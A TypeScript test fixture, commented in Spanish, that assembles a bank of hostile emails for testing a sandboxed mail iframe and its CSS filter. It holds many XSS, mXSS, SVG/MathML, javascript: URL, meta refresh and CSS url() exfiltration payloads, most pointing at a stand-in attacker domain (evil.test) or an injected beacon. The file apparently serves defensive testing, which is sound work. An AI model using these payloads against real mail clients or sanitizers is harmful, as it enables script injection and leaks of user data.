// El banco de correos hostiles contra el marco del correo (`sandbox="allow-same-origin"` sin scripts + el filtro propio de CSS).
//
// Cada ataque lleva un nombre, una familia y el HTML del correo. Las direcciones de fuera salen de `E` (`http` y `https`, de un
// dominio que no existe: las pruebas lo interceptan y apuntan lo que **sale del navegador**) y cada una lleva su nombre en la
// ruta, para saber cuál fue. Lo que se espera de todos, sin excepción (salvo las imágenes `https:` cuando se pulsa «mostrar
// imágenes»): no corre nada, no sale ninguna petición, no se toca la página de fuera y no se abre nada (ni ventana ni navegación).
//
// Las familias: `css` (CSS disfrazado, at-reglas, propiedades nuevas, anidado, `:visited`, desajustes entre el filtro y el
// navegador), `svg`, `mathml`, `mxss` (mutaciones al volver a leer el HTML), `meta` (refresh, base, link, object…), `formulario`,
// `enlace` (target, esquemas) y `varios`.

export type Direcciones = { http: string; https: string };
export type Ataque = {
    nombre: string;
    familia: "css" | "svg" | "mathml" | "mxss" | "meta" | "formulario" | "enlace" | "varios";
    html: string;
};

/** Marca de «esto se ejecutó»: avisa a fuera, y a la ventana de arriba si pudiera. */
const EJECUTA = (E: Direcciones, n: string) => `new Image().src='${E.http}/ejecuta-${n}';try{top.__ataca='${n}'}catch(e){};window.__ataca='${n}'`;

/** Un cuerpo de ejemplo con lo que los selectores de los ataques buscan. */
const BASE = `<div class="a"><p class="b t" id="i">Hola <a href="https://ejemplo.org/enlace" class="l">enlace</a> <span class="s">dos</span></p></div>`;

const conEstilo = (css: string) => `<style>${css}</style>${BASE}`;
const conAtributo = (css: string) => `<div class="a"><p class="b t" style="${css.replace(/"/g, "&quot;")}">Hola</p></div>`;

export function ataques(E: Direcciones): Ataque[] {
    const u = (n: string) => `${E.http}/${n}`;
    const s = (n: string) => `${E.https}/${n}`;
    const lista: Ataque[] = [];
    const css = (nombre: string, hoja: string) => lista.push({ nombre: `css/${nombre}`, familia: "css", html: conEstilo(hoja) });
    const attr = (nombre: string, decl: string) => lista.push({ nombre: `css-attr/${nombre}`, familia: "css", html: conAtributo(decl) });
    const otro = (familia: Ataque["familia"], nombre: string, html: string) => lista.push({ nombre: `${familia}/${nombre}`, familia, html });

    // ─── CSS disfrazado ────────────────────────────────────────────────────────────────────────────────────────────
    css("import", `@import url(${u("import1.css")}); @import "${u("import2.css")}"; @import url("${s("import3.css")}") screen; .t{color:red}`);
    css("import-tras-regla", `.t{color:red} @import url(${u("import4.css")}); @IMPORT '${u("import5.css")}';`);
    css("font-face", `@font-face{font-family:T;src:url(${u("fuente1.woff2")})} .t{font-family:T}`);
    css("font-face-https", `@font-face{font-family:T;src:url("${s("fuente2.woff2")}") format("woff2")} .t{font-family:T}`);
    css("font-face-media", `@media screen{@font-face{font-family:T;src:url(${u("fuente3.woff2")})}} .t{font-family:T}`);
    css("fondo-http", `.t{background:url(${u("fondo1.gif")})}`);
    css("fondo-https", `.t{background:url("${s("fondo2.gif")}")}`);
    css("fondo-protocolo-relativo", `.t{background:url(//evil.test/fondo3.gif)}`);
    css("fondo-relativo", `.t{background:url(/api/v1/correo/cuentas)} .b{background-image:url(../x.gif)}`);
    css("escape-hex", `.t{background:\\75rl(${u("esc1.gif")})}`);
    css("escape-hex-largo", `.t{background:\\000075rl(${u("esc2.gif")})}`);
    css("escape-medio", `.t{background:u\\72l(${u("esc3.gif")})}`);
    css("escape-parentesis", `.t{background:url\\28 ${u("esc4.gif")}\\29}`);
    css("escape-salto", `.t{background:ur\\\nl(${u("esc5.gif")})}`);
    css("escape-nombre-propiedad", `.t{b\\61ckground:url(${u("esc6.gif")})}`);
    css("escape-selector", `.t\\{x{background:url(${u("esc7.gif")})}`);
    css("comentario-dentro", `.t{background:ur/**/l(${u("com1.gif")})} .b{background:url/**/(${u("com2.gif")})} .s{background:u/**/rl(${u("com3.gif")})}`);
    css("comentario-abierto", `.t{color:red} /* ${"x".repeat(20)} .b{background:url(${u("com4.gif")})}`);
    css("comentario-en-cadena", `.t{content:"/*"} .b{background:url(${u("com5.gif")})} .s{content:"*/"}`);
    css("mayusculas", `.t{background:URL(${u("may1.gif")})} .b{background:Url(${u("may2.gif")})} .s{background:uRL (${u("may3.gif")})}`);
    css("espacios", `.t{background:url( "${u("esp1.gif")}" )} .b{background:url(\n${u("esp2.gif")}\n)} .s{background:\turl(\t${u("esp3.gif")})}`);
    css("nul-y-control", `.t{background:u\u0000rl(${u("nul1.gif")})} .b{background:ur\u000cl(${u("nul2.gif")})} .s{background:url\u200b(${u("nul3.gif")})}`);
    css("important", `.t{background:url(${u("imp1.gif")})!important} .b{background:url(${u("imp2.gif")}) ! important} .s{background:/**/url(${u("imp3.gif")})}`);
    css("image-set", `.t{background-image:image-set("${u("set1.gif")}" 1x)} .b{background:-webkit-image-set(url(${u("set2.gif")}) 1x)} .s{background-image:image-set(${u("set3.gif")} 1x)}`);
    css("cross-fade-y-demas", `.t{background:cross-fade(url(${u("cf1.gif")}),red,50%)} .b{background:element(#i)} .s{background:paint(x)} .l{background:image("${u("img1.gif")}")} .a{background:src("${u("src1.gif")}")}`);
    css("attr-url", `.t{background-image:attr(title type(<url>))} .b{background:attr(title url)} .s{content:attr(title url)}`);
    css("if-y-funciones-nuevas", `.t{background:if(style(--x: 1): url(${u("if1.gif")}); else: none)} .b{background:light-dark(url(${u("ld1.gif")}),url(${u("ld2.gif")}))} .s{background:env(safe-area-inset-top, url(${u("env1.gif")}))}`);
    css("content-url", `.t::before{content:url(${u("cont1.gif")})} .t::after{content:"x" url(${u("cont2.gif")})} .t::marker{content:url(${u("cont3.gif")})} .t::placeholder{background:url(${u("cont4.gif")})}`);
    css("otras-propiedades-con-url", `.t{list-style-image:url(${u("ot1.gif")});cursor:url(${u("ot2.cur")}),auto;border-image-source:url(${u("ot3.gif")});mask-image:url(${u("ot4.svg")});-webkit-mask-image:url(${u("ot5.svg")});shape-outside:url(${u("ot6.gif")});clip-path:url(${u("ot7.svg")}#c);filter:url(${u("ot8.svg")}#f);-webkit-box-reflect:below 0 url(${u("ot9.gif")});offset-path:url(${u("ot10.svg")});background-image:image(${u("ot11.gif")})}`);
    css("propiedades-con-cadena", `.t{background-image:image-set("${u("pc1.gif")}" 1x);border-image:image-set("${u("pc2.gif")}" 1x) 30;mask:image-set("${u("pc3.gif")}" 1x);list-style:image-set("${u("pc4.gif")}" 1x)}`);
    css("variables", `:root{--a:url(${u("var1.gif")});--b:image-set("${u("var2.gif")}" 1x)} .t{background:var(--a)} .b{background:var(--b)}`);
    css("variables-troceadas", `.t{--x:ur;--y:l(${u("var3.gif")});background:var(--x)var(--y)} .b{--p:"${u("var4.gif")}";background:image-set(var(--p) 1x)}`);
    css("registrada", `@property --u{syntax:"<url>";inherits:false;initial-value:url(${u("prop1.gif")})} .t{background:var(--u)}`);
    css("keyframes", `@keyframes k{from{background:url(${u("kf1.gif")})}to{background:url(${u("kf2.gif")})}} .t{animation:k 1s infinite}`);
    css("namespace-charset-page", `@charset "utf-8"; @namespace url(${u("ns1")}); @page{background:url(${u("pg1.gif")})} .t{color:red}`);
    css("layer-container-scope", `@layer a{.t{background:url(${u("ly1.gif")})}} @container (min-width:1px){.t{background:url(${u("ct1.gif")})}} @scope (.a){.t{background:url(${u("sc1.gif")})}}`);
    css("supports-starting-style", `@supports (display:grid){.t{background:url(${u("sp1.gif")})}} @starting-style{.t{background:url(${u("ss1.gif")})}}`);
    css("scope-con-limite", `@scope (.a) to (.s){:scope .t{background:url(${u("sc2.gif")})} .t{content:url(${u("sc3.gif")})}}`);
    css("view-transition-y-demas", `@view-transition{navigation:auto} @position-try --p{top:0} @font-palette-values --x{font-family:T;base-palette:1} @counter-style c{system:cyclic;symbols:url(${u("cs1.gif")})} @function --f(){result:url(${u("fn1.gif")})}`);
    css("moz-document-y-viejos", `@-moz-document url-prefix(){.t{background:url(${u("md1.gif")})}} @document url(${u("md2")}){.t{background:red}} @viewport{width:device-width}`);
    css("media-con-dentro", `@media screen{@import url(${u("mi1.css")}); .t{background:url(${u("mi2.gif")})}} @media (min-width:1px){.b{background:url(${u("mi3.gif")})}}`);
    css("media-oscuro-impresion", `@media (prefers-color-scheme:dark){.t{background:url(${u("mo1.gif")})}} @media print{.t{background:url(${u("mo2.gif")})}}`);
    css("anidado", `.a{.t{background:url(${u("an1.gif")})} & .b{background:url(${u("an2.gif")})}} .t{color:red;&:hover{background:url(${u("an3.gif")})}}`);
    css("anidado-con-media", `.t{@media screen{background:url(${u("an4.gif")})} @supports (x:y){background:url(${u("an5.gif")})}}`);
    css("visited", `a:visited{background:url(${u("vi1.gif")})} a:visited::before{content:url(${u("vi2.gif")})} a:link{color:red} a:visited{color:green} .a:has(a:visited){background:url(${u("vi3.gif")})} a:any-link:visited .s{background:url(${u("vi4.gif")})}`);
    css("selectores-de-exfiltracion", `a[href^="https://ejemplo.org/e"]{background:url(${u("ex1.gif")})} a[href*="ejemplo"]::after{content:url(${u("ex2.gif")})} .l[href$="/enlace"]{list-style:url(${u("ex3.gif")})}`);
    css("selectores-raros", `:is(.t,.b){background:url(${u("sl1.gif")})} :where(#i){background:url(${u("sl2.gif")})} :root{background:url(${u("sl3.gif")})} *|*{background:url(${u("sl4.gif")})} html,body{background:url(${u("sl5.gif")})}`);
    css("posicion-fija", `.t{position:fixed;top:0;left:0;width:100%;height:100%;z-index:2147483647;background:red} .b{POSITION:FIXED!important;inset:0} .s{position:-webkit-sticky;top:0} .l{position:sticky}`);
    css("posicion-fija-comentada", `.t{position:fi/**/xed;top:0} .b{position:\\66ixed} .s{position:fixed\u0000}`);
    css("alturas-de-ventana", `.t{height:400vh} .b{min-height:100dvh;height:calc(4*100svh)} .s{height:50lvh} .l{height:calc(var(--n)*1vmin);--n:400} .a{height:400cqh;width:400cqw;min-height:100cqmin}`);
    css("alturas-enormes", `.t{height:99999999px;width:99999999px} .b{margin-top:1e9px;padding-bottom:1e9px} .s{transform:scale(100000)} .l{font-size:1e6px}`);
    css("tamano-con-calc", `.t{height:calc(1px*1e9);min-height:calc(100% * 1000)} .b{aspect-ratio:1/100000;width:100%}`);
    css("zoom-behavior-binding", `.t{zoom:1000;behavior:url(${u("bh1.htc")});-moz-binding:url(${u("bn1.xml")}#x);width:expression(alert(1))} .b{-ms-behavior:url(${u("bh2.htc")})}`);
    css("propiedades-nuevas", `.t{anchor-name:--a;position-anchor:--a;position-area:top;view-transition-name:x;container-type:size;contain:size;content-visibility:hidden;field-sizing:content;interpolate-size:allow-keywords;appearance:base-select;corner-shape:squircle;overlay:auto;interactivity:inert;scroll-timeline:--s;animation-timeline:scroll();text-wrap:balance;reading-flow:grid-rows;timeline-scope:--x;position-try:flip-block;position-visibility:anchors-visible;transition-behavior:allow-discrete}`);
    css("propiedades-nuevas-con-recursos", `.t{background:image(${u("pn1.gif")});mask-border-source:url(${u("pn2.gif")});-webkit-mask-box-image:url(${u("pn3.gif")});border-image:url(${u("pn4.gif")}) 1;cursor:image-set("${u("pn5.gif")}" 1x),auto;font-family:local(x);src:url(${u("pn6.woff")});font-variation-settings:"a" 1}`);
    css("funciones-nuevas", `.t{width:round(up,100px,10px);color:color-mix(in srgb,red,blue);background:conic-gradient(from 0deg,red,blue);height:anchor-size(width);margin:calc(sign(1px)*1px);background-image:linear-gradient(to right,rgb(0 0 0/0.5),transparent)} .b{background:image(url(${u("fnn1.gif")}))} .s{width:random(1px,5px)}`);
    css("gradientes-con-recursos", `.t{background:linear-gradient(url(${u("gr1.gif")}),red)} .b{background:repeating-linear-gradient(red,blue 10%),url(${u("gr2.gif")})} .s{background:radial-gradient(circle,red,blue),image-set("${u("gr3.gif")}" 1x)}`);
    css("regla-despues-de-llave-suelta", `} .t{background:url(${u("ls1.gif")})} { .b{background:url(${u("ls2.gif")})}`);
    css("declaracion-sin-cerrar", `.t{background:url(${u("sc4.gif")})`);
    css("declaracion-con-llaves", `.t{color:red;background:{url(${u("ll1.gif")})};x:}url(${u("ll2.gif")}){}`);
    css("css-en-comentarios-html", `<!-- .t{background:url(${u("ch1.gif")})} --> .b{background:url(${u("ch2.gif")})} <!--`);
    css("juego-de-comillas", `.t{content:"${"\\"}"; background:url(${u("jc1.gif")})} .b{content:'; background:url(${u("jc2.gif")})'} .s{content:"a\nb";background:url(${u("jc3.gif")})}`);

    // Desajustes entre cómo parte el filtro y cómo lee el navegador: lo que el filtro da por texto (selectores, valores, consultas)
    // y el navegador por estructura. Ninguno debe dejar pasar nada.
    css("desajuste-barra-comilla-en-selector", `.a{x:[} ]\\" ; background:image-set("${u("ds1.gif")}" 1x); " { color:red }`);
    css("desajuste-barra-comilla-sin-corchete", `.t\\"x;background:image-set("${u("ds2.gif")}" 1x);y"{color:red}`);
    css("desajuste-corchete-sin-cerrar", `.a{x:[} ] ; background:url(${u("ds3.gif")}) ; { color:red }`);
    css("desajuste-corchete-y-image-set", `.a{x:[} ] ; background:image-set("${u("ds4.gif")}" 1x) ; { color:red }`);
    css("desajuste-parentesis-sin-cerrar", `.a{x:(} ) ; background:image-set("${u("ds5.gif")}" 1x) ; { color:red }`);
    css("desajuste-parentesis-corchete", `.a{x:([)] ; background:image-set("${u("ds6.gif")}" 1x); y:(]) } .b{color:red}`);
    css("desajuste-cadena-con-salto", `.a{x:"} \n ; background:image-set("${u("ds7.gif")}" 1x) ; z:"} .b{color:red}`);
    css("desajuste-salto-en-selector", `.t[x="\n"] , .b { background:image-set("${u("ds8.gif")}" 1x) }  .s[y="`);
    css("desajuste-media-con-llaves", `@media (x{) .t{background:image-set("${u("ds9.gif")}" 1x)} .b{color:red} ) { .s{color:blue} }`);
    css("desajuste-media-con-punto-y-coma", `@media (x;background:image-set("${u("ds10.gif")}" 1x);) { .s{color:blue} }`);
    css("desajuste-media-parentesis-corchete", `@media ([) .t{color:red} ] ) { .s{background:url(${u("ds11.gif")})} .t{color:blue} }`);
    css("desajuste-selector-con-punto-y-coma", `.t:is(;background:image-set("${u("ds12.gif")}" 1x);){color:red} .b{color:blue}`);
    css("desajuste-selector-con-llave-en-parentesis", `.t:is({) .b{background:image-set("${u("ds13.gif")}" 1x)} } ){color:red}`);
    css("desajuste-selector-con-arroba-en-cadena", `.t[x="@import url(${u("ds14.css")});"]{color:red} .b[y="{"]{background:url(${u("ds15.gif")})} .s[z="}"]{color:blue}`);
    css("desajuste-valor-con-arroba", `.t{x:@import url(${u("ds16.css")});y:@font-face;color:red} .b{background:@font-face}`);
    css("desajuste-valor-que-no-cierra-y-selector-que-si", `.a{x:foo(} ) .b {color:red} .c{background:url(${u("ds17.gif")})}`);
    css("desajuste-doble-hoja", `.t{x:(} </style><style>) .b{background:image-set("${u("ds18.gif")}" 1x)}`);

    // El mismo CSS pero en `style="…"`.
    attr("url", `background:url(${u("a1.gif")})`);
    attr("url-entidades", `background:&#117;rl(${u("a2.gif")})`);
    attr("url-hex-en-entidad", `background:&#92;75rl(${u("a3.gif")})`);
    attr("image-set", `background:image-set('${u("a4.gif")}' 1x)`);
    attr("attr-url", `background-image:attr(title type(<url>))`);
    attr("posicion", `position:fixed;top:0;left:0;width:100vw;height:100vh;background:red`);
    attr("expresion", `width:expression(alert(1));behavior:url(${u("a5.htc")})`);
    attr("variables", `--a:url(${u("a6.gif")});background:var(--a)`);
    attr("comilla-sin-cerrar", `x:'; background:url(${u("a7.gif")})`);
    attr("desajuste-parentesis", `x:( ; background:image-set("${u("a8.gif")}" 1x) ; y:)`);
    attr("desajuste-cadena-con-salto", `x:"\n; background:image-set("${u("a9.gif")}" 1x); y:"`);
    lista.push({ nombre: "css-attr/data-estilo-directo", familia: "css", html: `<p class="t" data-estilo="background:url(${u("a10.gif")})" data-e="0" data-imagen="x">Hola</p>` });
    lista.push({ nombre: "css-attr/style-en-mayusculas", familia: "css", html: `<p STYLE="background:url(${u("a11.gif")})" Style='background:url(${u("a12.gif")})'>Hola</p><p title=">" style="background:url(${u("a13.gif")})">x</p>` });
    lista.push({ nombre: "css-attr/style-con-espacios-y-saltos", familia: "css", html: `<p style\n=\n"background:url(${u("a14.gif")})">x</p><p\nstyle='background:url(${u("a15.gif")})'>y</p><p/style="background:url(${u("a16.gif")})">z</p>` });
    lista.push({ nombre: "css-attr/body", familia: "css", html: `<html><body style="background:url(${u("b1.gif")});position:fixed" bgcolor="red" background="${u("b2.gif")}" onload="${EJECUTA(E, "body")}"><p>Hola</p></body></html>` });
    lista.push({ nombre: "css-attr/body-con-bgcolor-hostil", familia: "css", html: `<body bgcolor="red;background:url(${u("b3.gif")})"><p>Hola</p></body>` });
    lista.push({ nombre: "css-attr/atributos-de-fondo", familia: "css", html: `<table background="${u("b4.gif")}"><tr><td background="${u("b5.gif")}" bgcolor="url(${u("b6.gif")})">x</td></tr></table><img lowsrc="${u("b7.gif")}" dynsrc="${u("b8.gif")}">` });
    lista.push({ nombre: "css/style-media-print-y-type", familia: "css", html: `<style media="print">.t{background:url(${u("m1.gif")})}</style><style type="text/css">.b{background:url(${u("m2.gif")})}</style><style type="text/x-evil">.s{background:url(${u("m3.gif")})}</style>${BASE}` });
    lista.push({ nombre: "css/style-sin-cerrar", familia: "css", html: `${BASE}<style>.t{background:url(${u("m4.gif")})}` });
    lista.push({ nombre: "css/style-dentro-de-otras-etiquetas", familia: "css", html: `<svg><style>.t{background:url(${u("m5.gif")})}</style></svg><math><style>.b{background:url(${u("m6.gif")})}</style></math><noscript><style>.s{background:url(${u("m7.gif")})}</style></noscript><template><style>.l{background:url(${u("m8.gif")})}</style></template><textarea><style>.a{background:url(${u("m9.gif")})}</style></textarea><title><style>.t{background:url(${u("m10.gif")})}</style></title><xmp><style>.t{background:url(${u("m11.gif")})}</style></xmp>${BASE}` });
    lista.push({ nombre: "css/style-anidado-y-cdata", familia: "css", html: `<style><style>.t{background:url(${u("m12.gif")})}</style></style><style><![CDATA[.t{background:url(${u("m13.gif")})}]]></style>${BASE}` });
    lista.push({ nombre: "css/style-roto-por-comentario", familia: "css", html: `<style>.t{color:red}/*</style><p class="t" style="background:url(${u("m14.gif")})">*/</style>${BASE}` });
    lista.push({ nombre: "css/style-con-script-dentro", familia: "css", html: `<style><script>${EJECUTA(E, "style")}</script>.t{color:red}</style>${BASE}` });

    // ─── Imágenes (las que sí cuentan para «mostrar imágenes») ────────────────────────────────────────────────────
    otro("varios", "img-http-https-relativa", `<img src="${u("i1.gif")}"><img src="${s("i2.gif")}"><img src="//evil.test/i3.gif"><img src="/api/v1/correo/cuentas"><img src="i4.gif">`);
    otro("varios", "img-srcset-y-picture", `<img srcset="${u("i5.gif")} 1x, ${s("i6.gif")} 2x" src="${u("i7.gif")}"><picture><source srcset="${u("i8.gif")}"><img src="${u("i9.gif")}"></picture>`);
    otro("varios", "img-otros-atributos", `<img src="x" lowsrc="${u("i10.gif")}" dynsrc="${u("i11.mpg")}" longdesc="${u("i12")}" ping="${u("i13")}" usemap="#m"><input type="image" src="${u("i14.gif")}">`);
    otro("varios", "img-data-no-imagen", `<img src="data:text/html,<script>${EJECUTA(E, "img-data")}</script>"><img src="data:application/javascript,${EJECUTA(E, "img-js")}"><img src="data:image/png;base64,AAAA"><img src="data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg'%3E%3Cimage href='${u("i15.gif")}'/%3E%3C/svg%3E">`);
    otro("varios", "img-blob-file-ftp", `<img src="blob:${E.http}/uuid"><img src="file:///etc/passwd"><img src="ftp://evil.test/x.gif"><img src="javascript:${EJECUTA(E, "img-js2")}"><img src="view-source:${u("x")}">`);
    otro("varios", "img-entidades-y-espacios", `<img src="&#104;ttps://evil.test/i16.gif"><img src=" ${s("i17.gif")}"><img src="${s("i18.gif")}\n"><img src="h\ttps://evil.test/i19.gif"><img src="HTTPS://evil.test/i20.gif">`);

    // ─── SVG ──────────────────────────────────────────────────────────────────────────────────────────────────────
    const svgPeligroso = (E_: Direcciones) =>
        `<svg xmlns="http://www.w3.org/2000/svg" onload="${EJECUTA(E_, "svgimg")}"><script>${EJECUTA(E_, "svgimg-script")}</script><style>@import url(${E_.http}/svgimg-import.css);</style><image href="${E_.http}/svgimg-imagen.gif" width="10" height="10"/><foreignObject><iframe xmlns="http://www.w3.org/1999/xhtml" src="${E_.http}/svgimg-marco"></iframe></foreignObject><rect width="10" height="10" fill="url(${E_.http}/svgimg-relleno)"/></svg>`;
    const svg64 = Buffer.from(svgPeligroso(E)).toString("base64");
    otro("svg", "onload", `<svg onload="${EJECUTA(E, "svg1")}" width="10"><circle r="5"/></svg>`);
    otro("svg", "script", `<svg><script>${EJECUTA(E, "svg2")}</script></svg><svg><script href="${u("svg3.js")}"></script></svg>`);
    otro("svg", "foreignobject", `<svg><foreignObject><iframe src="${u("svg4")}"></iframe><img src=x onerror="${EJECUTA(E, "svg5")}"></foreignObject></svg>`);
    otro("svg", "use-y-image", `<svg><use href="${u("svg6.svg")}#x"/><use xlink:href="${u("svg7.svg")}#x"/><image href="${u("svg8.gif")}"/><image xlink:href="${u("svg9.gif")}"/></svg>`);
    otro("svg", "enlace-javascript", `<svg><a xlink:href="javascript:${EJECUTA(E, "svg10")}"><text y="10">x</text></a><a href="javascript:${EJECUTA(E, "svg11")}"><text y="20">y</text></a></svg>`);
    otro("svg", "animate-y-set", `<svg><set attributeName="onmouseover" to="${EJECUTA(E, "svg12")}"/><animate attributeName="href" values="javascript:${EJECUTA(E, "svg13")}" begin="0s" onbegin="${EJECUTA(E, "svg14")}"/><animate onbegin="${EJECUTA(E, "svg15")}" attributeName="x" dur="1s"/></svg>`);
    otro("svg", "style-con-import", `<svg><style>@import url(${u("svg16.css")}); *{background:url(${u("svg17.gif")})}</style></svg>`);
    otro("svg", "imagen-con-svg-peligroso-base64", `<img src="data:image/svg+xml;base64,${svg64}" width="50" height="50"><img src="data:image/svg+xml;utf8,${encodeURIComponent(svgPeligroso(E))}">`);
    otro("svg", "fondo-con-svg-peligroso", `<div class="t" style="background:url(data:image/svg+xml;base64,${svg64}) no-repeat;height:50px">x</div><style>.b{background-image:url("data:image/svg+xml;utf8,${encodeURIComponent(svgPeligroso(E))}")}</style>${BASE}`);
    otro("svg", "object-embed-con-svg", `<object data="data:image/svg+xml;base64,${svg64}" type="image/svg+xml"></object><embed src="data:image/svg+xml;base64,${svg64}" type="image/svg+xml"><iframe src="data:image/svg+xml;base64,${svg64}"></iframe>`);
    otro("svg", "cdata-y-desc", `<svg><desc><![CDATA[</desc><img src=x onerror="${EJECUTA(E, "svg18")}">]]></desc></svg><svg></p><style><a id="</style><img src=1 onerror=${EJECUTA(E, "svg19")}>"></style></svg>`);
    otro("svg", "svg-dentro-de-enlace-y-tabla", `<table><svg onload="${EJECUTA(E, "svg20")}"><tr><td><a href="https://ejemplo.org"><svg onload="${EJECUTA(E, "svg21")}"></svg></a></td></tr></svg></table>`);

    // ─── MathML ───────────────────────────────────────────────────────────────────────────────────────────────────
    otro("mathml", "href-javascript", `<math href="javascript:${EJECUTA(E, "m1")}"><mi>x</mi></math><math><mi xlink:href="javascript:${EJECUTA(E, "m2")}">y</mi></math>`);
    otro("mathml", "maction", `<math><maction actiontype="statusline#http://evil.test" xlink:href="javascript:${EJECUTA(E, "m3")}"><mtext>x</mtext></maction></math>`);
    otro("mathml", "annotation-xml", `<math><annotation-xml encoding="text/html"><iframe srcdoc="<script>${EJECUTA(E, "m4")}</script>"></iframe><img src=x onerror="${EJECUTA(E, "m5")}"></annotation-xml></math>`);
    otro("mathml", "mglyph-style-mxss", `<math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;/mglyph&gt;&lt;img&Tab;src=1&Tab;onerror=${EJECUTA(E, "m6").replace(/'/g, "&apos;")}&gt;">`);
    otro("mathml", "form-mtext-mglyph", `<form><math><mtext></form><form><mglyph><style></math><img src onerror="${EJECUTA(E, "m7")}">`);
    otro("mathml", "option-fakefake", `<math><mtext><option><FAKEFAKE><option></option><mglyph><svg></svg><style></style><a title="</mglyph></svg><img src onerror='${EJECUTA(E, "m8")}'>">`);
    otro("mathml", "style-y-link", `<math><style>.t{background:url(${u("m9.gif")})}</style><link rel="stylesheet" href="${u("m10.css")}"></math>`);
    otro("mathml", "mi-con-script", `<math><mi><script>${EJECUTA(E, "m11")}</script></mi><mtext><img src=x onerror="${EJECUTA(E, "m12")}"></mtext></math>`);

    // ─── mXSS: lo que cambia al volver a leer el HTML ya limpio ───────────────────────────────────────────────────
    otro("mxss", "noscript", `<noscript><p title="</noscript><img src=x onerror='${EJECUTA(E, "x1")}'>">`);
    otro("mxss", "svg-style-a", `<svg></p><style><a id="</style><img src=1 onerror='${EJECUTA(E, "x2")}'>">`);
    otro("mxss", "select-template-style", `<select><template><style><a title="</style><img src onerror='${EJECUTA(E, "x3")}'>">`);
    otro("mxss", "title-xmp-iframe-noembed", `<title><img title="</title><img src onerror='${EJECUTA(E, "x4")}'>"></title><xmp><img title="</xmp><img src onerror='${EJECUTA(E, "x5")}'>"></xmp><noembed><img title="</noembed><img src onerror='${EJECUTA(E, "x6")}'>"></noembed><noframes><img title="</noframes><img src onerror='${EJECUTA(E, "x7")}'>"></noframes>`);
    otro("mxss", "etiquetas-rotas", `<<img src=x onerror="${EJECUTA(E, "x8")}">><img src=x on<b>error="${EJECUTA(E, "x9")}"><img src=x onerror=${EJECUTA(E, "x10")}//`);
    otro("mxss", "tabla-foster", `<table><tbody><img src=x onerror="${EJECUTA(E, "x11")}"><div onclick="${EJECUTA(E, "x12")}">x</div><tr><td><svg><a><circle></a></svg><style><img src=y onerror="${EJECUTA(E, "x13")}"></style></td></tr></tbody></table>`);
    otro("mxss", "namespace-confusion", `<form><math><mtext></form><form><mglyph><svg><mtext><textarea><a title="</textarea><img src onerror='${EJECUTA(E, "x14")}'>">`);
    otro("mxss", "comentarios-condicionales", `<!--[if gte mso 9]><img src=x onerror="${EJECUTA(E, "x15")}"><![endif]--><!--[if !mso]><!--><b>x</b><!--<![endif]--><!--><img src=x onerror="${EJECUTA(E, "x16")}">--><!--!><img src=x onerror="${EJECUTA(E, "x17")}">-->`);
    otro("mxss", "plaintext-listing-textarea", `<listing><img title="</listing><img src onerror='${EJECUTA(E, "x18")}'>"></listing><textarea><img title="</textarea><img src onerror='${EJECUTA(E, "x19")}'>"></textarea><plaintext><img src=x onerror="${EJECUTA(E, "x20")}">`);
    otro("mxss", "clobbering", `<form id="x"><input name="attributes"><input name="children"></form><a id="x"></a><a id="x" name="y"></a><img name="getElementById"><img id="cookie" name="cookie">`);
    otro("mxss", "atributos-con-entidades", `<a href="&#106;avascript:${EJECUTA(E, "x21")}">a</a><a href="java&NewLine;script:${EJECUTA(E, "x22")}">b</a><a href="&Tab;javascript:${EJECUTA(E, "x23")}">c</a><a href="&#x6A;&#x61;vascript&colon;${EJECUTA(E, "x24")}">d</a>`);
    otro("mxss", "atributos-sin-comillas-y-barras", `<img/src=x/onerror=${EJECUTA(E, "x25")}><img src=x onerror=${EJECUTA(E, "x26")}><div onmouseover=${EJECUTA(E, "x27")}>x</div><a href=javascript:${EJECUTA(E, "x28")}>y</a>`);
    otro("mxss", "unicode-y-nulos", `<img src=x onerror\u0000="${EJECUTA(E, "x29")}"><scr\u0000ipt>${EJECUTA(E, "x30")}</scr\u0000ipt><ｓｃｒｉｐｔ>${EJECUTA(E, "x31")}</ｓｃｒｉｐｔ><img src=x onérror="${EJECUTA(E, "x32")}">`);
    otro("mxss", "template-y-slot", `<template><script>${EJECUTA(E, "x33")}</script><img src=x onerror="${EJECUTA(E, "x34")}"></template><slot name=x><img src=x onerror="${EJECUTA(E, "x35")}"></slot><details open ontoggle="${EJECUTA(E, "x36")}"><summary>x</summary></details><div popover onbeforetoggle="${EJECUTA(E, "x37")}">p</div><button popovertarget=p>b</button>`);

    // ─── meta, base, link, object y compañía ──────────────────────────────────────────────────────────────────────
    otro("meta", "refresh", `<meta http-equiv="refresh" content="0;url=${u("meta1")}">${BASE}`);
    otro("meta", "refresh-javascript-data-relativo", `<meta http-equiv="refresh" content="0;url=javascript:${EJECUTA(E, "meta2")}"><meta http-equiv="REFRESH" content="0; URL=data:text/html,<script>${EJECUTA(E, "meta3")}</script>"><meta http-equiv="refresh" content="0;url=/api/v1/correo/cuentas"><meta http-equiv=refresh content='0;url=${s("meta4")}'>${BASE}`);
    otro("meta", "refresh-en-el-cuerpo-y-noscript", `<p>x</p><meta http-equiv="refresh" content="0;url=${u("meta5")}"><noscript><meta http-equiv="refresh" content="0;url=${u("meta6")}"></noscript>${BASE}`);
    otro("meta", "set-cookie-csp-referrer", `<meta http-equiv="set-cookie" content="x=1"><meta http-equiv="content-security-policy" content="default-src *; script-src * 'unsafe-inline'; img-src *"><meta name="referrer" content="unsafe-url"><meta name="color-scheme" content="dark">${BASE}`);
    otro("meta", "base", `<base href="${u("base1/")}"><base target="_top"><a href="https://ejemplo.org/rel">x</a><img src="rel.gif"><link rel="stylesheet" href="rel.css">${BASE}`);
    otro("meta", "base-con-relativas", `<base href="${E.https}/base2/"><a href="x/y">relativo</a><img src="rel2.gif"><p style="background:url(rel3.gif)">x</p>${BASE}`);
    otro("meta", "link-rel-de-todo", ["stylesheet", "prefetch", "preload", "dns-prefetch", "preconnect", "prerender", "modulepreload", "icon", "manifest", "import", "alternate", "next", "canonical"].map((rel, i) => `<link rel="${rel}" href="${u(`link${i}`)}" as="image" crossorigin>`).join("") + BASE);
    otro("meta", "link-en-cuerpo-y-style-imports", `<p><link rel="stylesheet" href="${u("link-a.css")}"></p><style>@import "${u("link-b.css")}";</style><link rel="stylesheet" media="print" href="${u("link-c.css")}">${BASE}`);
